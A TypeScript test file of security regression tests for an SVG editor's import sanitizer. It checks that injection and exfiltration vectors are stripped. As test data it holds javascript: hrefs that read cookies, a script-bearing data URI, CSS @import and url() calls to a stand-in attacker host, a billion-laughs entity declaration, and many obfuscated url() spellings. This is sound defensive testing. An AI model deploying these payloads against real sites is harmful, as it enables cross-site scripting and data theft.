/**
 * Security regression tests for the SVG import sanitizer.
 *
 * Each test demonstrates a concrete injection/exfiltration vector that an
 * untrusted opened/pasted/source-edited SVG could carry through `sanitizeSvg`
 * (or `dropXMLInternalSubset`). These are the tests that should have caught the
 * sanitizer-hardening findings (#1, #2, #3, #38, #39, #41, #42).
 */
import { describe, it, expect, beforeEach, afterEach, vi } from 'vitest'
import { NS } from '../../packages/svgcanvas/core/namespaces.js'
import * as sanitize from '../../packages/svgcanvas/core/sanitize.js'
import * as utilities from '../../packages/svgcanvas/core/utilities.js'

describe('sanitizeSvg — SVG <a> href scheme hardening (#1, #39)', () => {
  let container: HTMLDivElement
  let svg: SVGSVGElement
  let originalWarn: typeof console.warn
  const el = (name: string) => document.createElementNS(NS.SVG, name)

  beforeEach(() => {
    originalWarn = console.warn
    console.warn = () => {}
    container = document.createElement('div')
    svg = el('svg') as SVGSVGElement
    container.append(svg)
    document.body.append(container)
    utilities.init({ getSvgRoot: () => svg } as never)
  })
  afterEach(() => {
    container.remove()
    console.warn = originalWarn
  })

  it('strips a javascript: href on an SVG <a> (modern href)', () => {
    const a = el('a')
    a.setAttribute('href', 'javascript:alert(document.cookie)')
    a.append(el('rect'))
    svg.append(a)

    sanitize.sanitizeSvg(a)

    expect(a.hasAttribute('href')).toBe(false)
    expect(a.getAttributeNS(NS.XLINK, 'href')).toBeNull()
  })

  it('strips a javascript: href smuggled via legacy xlink:href on an SVG <a> (#39 mirror)', () => {
    const a = el('a')
    a.setAttributeNS(NS.XLINK, 'xlink:href', 'javascript:alert(1)')
    a.append(el('rect'))
    svg.append(a)

    sanitize.sanitizeSvg(a)

    expect(a.getAttribute('href') ?? '').not.toMatch(/javascript:/i)
    expect(a.hasAttribute('href')).toBe(false)
    expect(a.getAttributeNS(NS.XLINK, 'href')).toBeNull()
  })

  it('keeps a safe http(s) href and a fragment href on an SVG <a>', () => {
    const a = el('a')
    a.setAttribute('href', 'https://example.com/page')
    svg.append(a)
    sanitize.sanitizeSvg(a)
    expect(a.getAttribute('href')).toBe('https://example.com/page')

    const a2 = el('a')
    a2.setAttribute('href', '#frag')
    svg.append(a2)
    sanitize.sanitizeSvg(a2)
    expect(a2.getAttribute('href')).toBe('#frag')
  })
})

describe('sanitizeSvg — <image> href scheme hardening (#2)', () => {
  let container: HTMLDivElement
  let svg: SVGSVGElement
  let originalWarn: typeof console.warn
  const el = (name: string) => document.createElementNS(NS.SVG, name)

  beforeEach(() => {
    originalWarn = console.warn
    console.warn = () => {}
    container = document.createElement('div')
    svg = el('svg') as SVGSVGElement
    container.append(svg)
    document.body.append(container)
    utilities.init({ getSvgRoot: () => svg } as never)
  })
  afterEach(() => {
    container.remove()
    console.warn = originalWarn
  })

  it('strips a non-image data: URI on <image>', () => {
    const img = el('image')
    img.setAttribute('href', 'data:text/html,<script>alert(1)</script>')
    svg.append(img)

    sanitize.sanitizeSvg(img)

    expect(img.hasAttribute('href')).toBe(false)
    expect(img.getAttributeNS(NS.XLINK, 'href')).toBeNull()
  })

  it('keeps http(s), data:image/*, and fragment hrefs on <image>', () => {
    const cases = [
      'https://example.com/x.png',
      'http://example.com/test.png',
      'data:image/png;base64,iVBORw0KGgo=',
      '#localref'
    ]
    for (const href of cases) {
      const img = el('image')
      img.setAttribute('href', href)
      svg.append(img)
      sanitize.sanitizeSvg(img)
      expect(img.getAttribute('href')).toBe(href)
    }
  })
})

describe('the address of a link', () => {
  let svg: SVGSVGElement
  const el = (name: string): Element => document.createElementNS(NS.SVG, name)

  beforeEach(() => {
    vi.spyOn(console, 'warn').mockImplementation(() => {})
    svg = el('svg') as SVGSVGElement
    document.body.append(svg)
    utilities.init({ getSvgRoot: () => svg } as never)
  })
  afterEach(() => {
    svg.remove()
    vi.restoreAllMocks()
  })

  const inText = (): Element => {
    const link = document.createElement('a')
    svg.append(el('foreignObject'))
    svg.lastElementChild!.append(link)
    return link
  }
  it.each<[string, () => Element]>([
    ['a link', () => el('a')], ['a picture', () => el('image')], ['a link in formatted text', inText]
  ])('%s keeps one exactly when the browser reads a web address in it', (_name, make) => {
    const written = 'ftp://example.invalid/x'
    const chars = [...Array(0x100).keys(), 0x2028, 0x3000, 0xFEFF].map((code) => String.fromCharCode(code))
    const hrefs = chars.flatMap((char) => [0, 1, 3, 4, written.length].map((at) => written.slice(0, at) + char + written.slice(at)))
    const reader = document.createElement('a')
    const stays = (href: string): boolean => {
      reader.setAttribute('href', href)
      return ['http:', 'https:'].includes(reader.protocol)
    }
    const kept = (href: string): boolean => {
      const link = make()
      if (!link.parentNode) svg.append(link)
      link.setAttribute('href', href)
      sanitize.sanitizeSvg(link)
      return link.hasAttribute('href')
    }
    expect(hrefs.filter((href) => kept(href) !== stays(href))).toEqual([])
    expect(new Set(hrefs.map(stays)).size, 'some stay, and some do not').toBe(2)
  })

  it.each([
    ['a', 'https://example.invalid/new', 'https://example.invalid/old'],
    ['image', 'new.png', 'old.png'],
    ['use', '#new', '#old'],
    ['linearGradient', '#new', '#old'],
    ['a', '', 'https://example.invalid/old']
  ])('%s with two link attributes keeps the one that browsers read: %s', (name, href, old) => {
    for (const order of [['href', 'xlink'], ['xlink', 'href']]) {
      const link = el(name)
      svg.append(link)
      for (const kind of order) {
        if (kind === 'href') link.setAttribute('href', href)
        else link.setAttributeNS(NS.XLINK, 'xlink:href', old)
      }
      sanitize.sanitizeSvg(link)
      expect(link.getAttribute('href'), order.join()).toBe(href)
      expect(link.hasAttributeNS(NS.XLINK, 'href'), order.join()).toBe(false)
    }
  })

  it.each([NS.SE, 'urn:example:other'])('an attribute of the namespace %s that is named like a link does not stay as one', (namespace) => {
    const link = el('a')
    svg.append(link)
    link.setAttributeNS(namespace, 'other:href', 'https://example.invalid/x')
    sanitize.sanitizeSvg(link)
    expect(link.getAttributeNames().filter((name) => name.endsWith('href'))).toEqual([])
  })
})

describe('sanitizeSvg — inline <style> CSS hardening (#3)', () => {
  let container: HTMLDivElement
  let svg: SVGSVGElement
  let originalWarn: typeof console.warn
  const el = (name: string) => document.createElementNS(NS.SVG, name)

  beforeEach(() => {
    originalWarn = console.warn
    console.warn = () => {}
    container = document.createElement('div')
    svg = el('svg') as SVGSVGElement
    container.append(svg)
    document.body.append(container)
    utilities.init({ getSvgRoot: () => svg } as never)
  })
  afterEach(() => {
    container.remove()
    console.warn = originalWarn
  })

  it('neutralizes @import / url() exfiltration in a <style> body', () => {
    const style = el('style')
    style.textContent = '@import url(https://attacker.example/leak?c=1); .x{fill:red}'
    svg.append(style)

    sanitize.sanitizeSvg(style)

    const css = style.textContent ?? ''
    expect(css).not.toMatch(/@import/i)
    expect(css).not.toMatch(/url\s*\(/i)
  })

  it('keeps a benign <style> rule', () => {
    const style = el('style')
    style.textContent = '.a { fill: #000; stroke: blue }'
    svg.append(style)

    sanitize.sanitizeSvg(style)

    expect(style.textContent).toContain('fill')
  })
})

describe('sanitizeSvg — data-*/se: attribute validation (#41)', () => {
  let container: HTMLDivElement
  let svg: SVGSVGElement
  let originalWarn: typeof console.warn
  const el = (name: string) => document.createElementNS(NS.SVG, name)

  beforeEach(() => {
    originalWarn = console.warn
    console.warn = () => {}
    container = document.createElement('div')
    svg = el('svg') as SVGSVGElement
    container.append(svg)
    document.body.append(container)
    utilities.init({ getSvgRoot: () => svg } as never)
  })
  afterEach(() => {
    container.remove()
    console.warn = originalWarn
  })

  it('drops an oversized data-* value (DoS smuggling channel)', () => {
    const rect = el('rect')
    rect.setAttribute('data-payload', 'x'.repeat(5000))
    svg.append(rect)

    sanitize.sanitizeSvg(rect)

    expect(rect.hasAttribute('data-payload')).toBe(false)
  })

  it('keeps a normal data-* attribute', () => {
    const rect = el('rect')
    rect.setAttribute('data-note', 'safe')
    svg.append(rect)

    sanitize.sanitizeSvg(rect)

    expect(rect.getAttribute('data-note')).toBe('safe')
  })
})

describe('sanitizeSvg — inline style url()/expression() filtering (#42)', () => {
  let container: HTMLDivElement
  let svg: SVGSVGElement
  let originalWarn: typeof console.warn
  const el = (name: string) => document.createElementNS(NS.SVG, name)

  beforeEach(() => {
    originalWarn = console.warn
    console.warn = () => {}
    container = document.createElement('div')
    svg = el('svg') as SVGSVGElement
    container.append(svg)
    document.body.append(container)
    utilities.init({ getSvgRoot: () => svg } as never)
  })
  afterEach(() => {
    container.remove()
    console.warn = originalWarn
  })

  it('does not promote a style declaration whose value contains url()', () => {
    const text = el('text')
    text.setAttribute('style', 'font-family:url(https://attacker.example/x)')
    svg.append(text)

    sanitize.sanitizeSvg(text)

    expect(text.getAttribute('font-family') ?? '').not.toMatch(/url\s*\(/i)
  })

  it('still promotes a safe style declaration', () => {
    const text = el('text')
    text.setAttribute('style', 'font-family:sans-serif')
    svg.append(text)

    sanitize.sanitizeSvg(text)

    expect(text.getAttribute('font-family')).toBe('sans-serif')
  })
})

describe('dropXMLInternalSubset — billion-laughs guard (#38)', () => {
  it('removes ENTITY declarations from a standard DOCTYPE internal subset', () => {
    const input = '<!DOCTYPE svg [ <!ENTITY lol "lol"> <!ENTITY lol2 "&lol;&lol;"> ]>\n<svg/>'
    const out = utilities.dropXMLInternalSubset(input)
    expect(out).not.toMatch(/<!ENTITY/i)
    expect(out).toContain('<svg/>')
  })

  it('leaves a DOCTYPE without an internal subset untouched', () => {
    const input = '<!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN" "x.dtd">\n<svg/>'
    expect(utilities.dropXMLInternalSubset(input)).toBe(input)
  })
})

describe('sanitizeSvg — url() to another file, however the name is written', () => {
  // To a browser each of these is the same name, so the sanitizer has to treat them alike.
  const names = ['url', 'URL', 'uRl', 'u\\72l', 'u\\72 l', '\\000075rl', '\\75\\52\\6C', '\\url', '\\u\\r\\l']
  const parse = (markup: string): Element => {
    const doc = new DOMParser().parseFromString(`<svg xmlns="${NS.SVG}">${markup}</svg>`, 'image/svg+xml')
    sanitize.sanitizeSvg(doc.documentElement)
    return doc.documentElement
  }
  let originalWarn: typeof console.warn
  beforeEach(() => {
    originalWarn = console.warn
    console.warn = () => {}
    const root = document.createElementNS(NS.SVG, 'svg')
    utilities.init({ getSvgRoot: () => root } as never)
  })
  afterEach(() => { console.warn = originalWarn })

  it.each(names)('removes a reference to another file from every attribute, a style attribute and <style>, spelling %#', (name) => {
    const url = `${name}(http://example.invalid/a.svg#x)`
    for (const attr of ['fill', 'stroke', 'filter', 'mask', 'clip-path']) {
      expect(parse(`<rect ${attr}="${url}"/>`).firstElementChild!.hasAttribute(attr), attr).toBe(false)
      expect(parse(`<rect ${attr}=" ${url}"/>`).firstElementChild!.hasAttribute(attr), `${attr}, space first`).toBe(false)
      expect(parse(`<rect style="${attr}:${url}"/>`).outerHTML, `style ${attr}`).not.toContain('example.invalid')
    }
    expect(parse(`<style>rect{fill:${url}}</style>`).outerHTML).not.toContain('example.invalid')
    expect(parse(`<foreignObject><p xmlns="${NS.HTML}" style="color:${url};font-size:9px">x</p></foreignObject>`).outerHTML)
      .not.toContain('example.invalid')
  })

  it('removes an escaped @import from <style>', () => {
    expect(parse('<style>@\\69mport "http://example.invalid/a.css";</style>').outerHTML).not.toContain('example.invalid')
  })

  it.each(names)('keeps a reference inside the file, spelling %#', (name) => {
    expect(parse(`<rect fill="${name}(#x)"/>`).firstElementChild!.getAttribute('fill')).toBe(`${name}(#x)`)
  })

  const attrs = ['clip-path', 'fill', 'filter', 'marker-end', 'marker-mid', 'marker-start', 'mask', 'stroke']
  const inMarkup = (value: string): string => value.replaceAll('&', '&amp;').replaceAll('"', '&quot;')

  it.each(attrs)('removes a %s that names another file next to other CSS', (attr) => {
    const FILE = 'http://example.invalid/a.svg#x'
    const values = [
      `/**/url(${FILE})`, `/*url(#*/url(${FILE})`, `/*url("#*/url(${FILE})`, `/*url('#x')*/ url("${FILE}")`,
      `url(#x) url(${FILE})`, `blur(1px) url(${FILE})`,
      `image-set("${FILE}" 1x)`, `-webkit-image-set("${FILE}" 1x)`, `IMAGE-SET( "${FILE}" 1x)`, `im\\61ge-set("${FILE}" 1x)`
    ]
    for (const value of values) {
      const inAttribute = parse(`<path ${attr}="${inMarkup(value)}"/>`).firstElementChild!
      expect(inAttribute.hasAttribute(attr), value).toBe(false)
      const inStyle = parse(`<path style="${attr}:${inMarkup(value)}"/>`)
      expect(inStyle.firstElementChild!.hasAttribute(attr), `style, ${value}`).toBe(false)
      expect(inStyle.outerHTML, `style, ${value}`).not.toContain('example.invalid')
    }
  })

  it.each([
    '@im<g>x</g>port "http://example.invalid/a.css";',
    '@im <!--c--> port "http://example.invalid/a.css";',
    '@im <![CDATA[port "http://example.invalid/a.css";]]>',
    'rect{fill:u<g>x</g>rl(http://example.invalid/a.svg#x)}',
    'rect{fill:u <!--c--> rl(http://example.invalid/a.svg#x)}'
  ])('leaves no reference to another file in <style>, form %#', (css) => {
    const style = parse(`<style>${css}</style>`).querySelector('style')!
    const read = [...style.childNodes].map((node) => node instanceof CharacterData && !(node instanceof Comment) ? node.data : '').join('')
    expect(read).not.toMatch(/@import|url\(/i)
  })

  it.each([
    ['.a{fill:red}', '.a{fill:red}'],
    ['<![CDATA[.a > .b{fill:red}]]>', '.a > .b{fill:red}'],
    ['.a{fill:red}<!--c-->.b{fill:blue}', '.a{fill:red}.b{fill:blue}']
  ])('keeps the harmless rules of a <style> as one text, form %#', (css, kept) => {
    const style = parse(`<style>${css}</style>`).querySelector('style')!
    expect([...style.childNodes].map((node) => [node.nodeType, node.nodeValue])).toEqual([[3, kept]])
  })

  it.each(attrs)('removes a %s that names another file, more forms', (attr) => {
    const FILE = 'url(http://example.invalid/a.svg#x)'
    const values = [
      ...['env(safe-area-inset-top, \'url("#\')', 'var(--a, \'url("#\')', 'var(--a, "url(\'#")'].map((before) => `${before} ${FILE}`),
      `if(media(print): "url('#"; else: ${FILE})`, `var(--a, "url('#", u\\72l(http://example.invalid/a.svg#x))`
    ]
    for (const value of values) {
      expect(parse(`<path ${attr}="${inMarkup(value)}"/>`).firstElementChild!.hasAttribute(attr), value).toBe(false)
    }
  })

  it.each(attrs)('keeps a %s that names only what is in the file', (attr) => {
    for (const value of ['none', '#ff0000', 'url(#x)', 'url("#x") red', 'blur(2px) url(#x)', 'url(#x) url(#y)',
      "url( '#x' )", 'URL(#x)', 'u\\72l(#x)', 'url(#a%20b)', 'url(#a\\:b)', 'var(--a, url(#x))', 'var(--a, red)']) {
      expect(parse(`<path ${attr}="${inMarkup(value)}"/>`).firstElementChild!.getAttribute(attr), value).toBe(value)
    }
  })
})
